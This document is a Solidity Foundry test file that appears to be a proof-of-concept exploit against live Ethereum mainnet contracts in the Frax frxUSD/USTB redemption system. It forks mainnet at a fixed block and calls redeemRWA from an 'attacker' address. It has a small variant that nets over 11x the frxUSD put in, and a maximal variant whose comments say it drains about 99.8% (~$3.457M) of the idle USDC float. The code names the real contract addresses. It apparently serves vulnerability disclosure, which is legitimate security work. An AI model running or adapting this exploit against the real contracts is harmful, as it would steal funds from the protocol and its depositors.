// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface ICoordinator {
    function redeemRWA(uint256 amount) external returns (uint256);
    function frxUSDCustodian() external view returns (address);
    function rwaUSDCRedeemer() external view returns (address);
}

interface ICustodian {
    function redeem(uint256 shares, address receiver, address owner) external returns (uint256);
    function maxRedeem(address owner) external view returns (uint256);
}

interface IRedemptionIdle {
    function maxUstbRedemptionAmount() external view returns (uint256, uint256);
    function getChainlinkPrice() external view returns (bool, uint256, uint256);
}

contract FraxNetUstbArbPoC is Test {
    address constant FRXUSD = 0xCAcd6fd266aF91b8AeD52aCCc382b4e165586E29;
    address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant USTB = 0x43415eB6ff9DB7E26A15b704e7A3eDCe97d31C4e;
    address constant COORD = 0x19D7Df1387e7722FcCcE2aab4B7FfC72e6592934;
    address constant USTB_CUST = 0x5fbAa3A3B489199338fbD85F7E3D444dc0504F33;
    address constant REDEEM_IDLE = 0x4c21B7577C8FE8b0B0669165ee7C8f67fa1454Cf;

    address attacker = address(0xA77A6E12);

    function setUp() public {
        vm.createSelectFork("https://ethereum.publicnode.com", 26_525_989);
    }

    function test_RWA_arb_small() public {
        // Attacker starts with 10,000 frxUSD (~$10k) and NO USTB allowlist
        deal(FRXUSD, attacker, 10_000e18);
        assertEq(IERC20(USTB).balanceOf(attacker), 0);
        assertEq(IERC20(USDC).balanceOf(attacker), 0);

        (uint256 maxUstb,) = IRedemptionIdle(REDEEM_IDLE).maxUstbRedemptionAmount();
        emit log_named_uint("maxUstbRedemptionAmount (USTB 6dec)", maxUstb);
        (, , uint256 price) = IRedemptionIdle(REDEEM_IDLE).getChainlinkPrice();
        emit log_named_uint("chainlink USTB price raw (6dec feed)", price);

        uint256 usdcBefore = IERC20(USDC).balanceOf(attacker);
        uint256 idleBefore = IERC20(USDC).balanceOf(REDEEM_IDLE);

        vm.startPrank(attacker);
        IERC20(FRXUSD).approve(COORD, 10_000e18);
        uint256 out = ICoordinator(COORD).redeemRWA(10_000e18);
        vm.stopPrank();

        uint256 usdcAfter = IERC20(USDC).balanceOf(attacker);
        emit log_named_uint("redeemRWA returned (USDC 6dec)", out);
        emit log_named_uint("attacker USDC gained (6dec)", usdcAfter - usdcBefore);
        emit log_named_uint("idle USDC before", idleBefore);
        emit log_named_uint("idle USDC after", IERC20(USDC).balanceOf(REDEEM_IDLE));
        emit log_named_uint("attacker frxUSD after", IERC20(FRXUSD).balanceOf(attacker));
        emit log_named_uint("attacker USTB after (must be 0)", IERC20(USTB).balanceOf(attacker));

        // 10,000 frxUSD should return ~$112,969 USDC at $11.296990/USTB, NOT ~$10,000
        assertGt(usdcAfter - usdcBefore, 100_000e6, "USDC out should be >> frxUSD in");
        assertEq(IERC20(USTB).balanceOf(attacker), 0, "attacker never held USTB");
    }

    function test_RWA_arb_max() public {
        deal(FRXUSD, attacker, 310_000e18);
        uint256 idleBefore = IERC20(USDC).balanceOf(REDEEM_IDLE);
        emit log_named_uint("idle USDC before", idleBefore);

        vm.startPrank(attacker);
        IERC20(FRXUSD).approve(COORD, 306_000e18);
        uint256 out = ICoordinator(COORD).redeemRWA(306_000e18);
        vm.stopPrank();

        emit log_named_uint("redeemRWA returned (USDC 6dec)", out);
        emit log_named_uint("attacker USDC after", IERC20(USDC).balanceOf(attacker));
        emit log_named_uint("idle USDC after", IERC20(USDC).balanceOf(REDEEM_IDLE));
        // ~306,000 frxUSD -> ~$3.457M USDC (11.3x), draining ~99.8% of the idle float
        assertGt(IERC20(USDC).balanceOf(attacker), 3_400_000e6);
    }

    function test_direct_custodian_redeem_blocked() public {
        // Direct path: attacker redeems frxUSD for USTB from the USTB custodian.
        // Expected: REVERT (attacker not on Superstate allowlist, cannot receive USTB).
        deal(FRXUSD, attacker, 100e18);
        vm.startPrank(attacker);
        IERC20(FRXUSD).approve(USTB_CUST, 100e18);
        vm.expectRevert();
        ICustodian(USTB_CUST).redeem(100e18, attacker, attacker);
        vm.stopPrank();
        assertEq(IERC20(USTB).balanceOf(attacker), 0);
    }
}
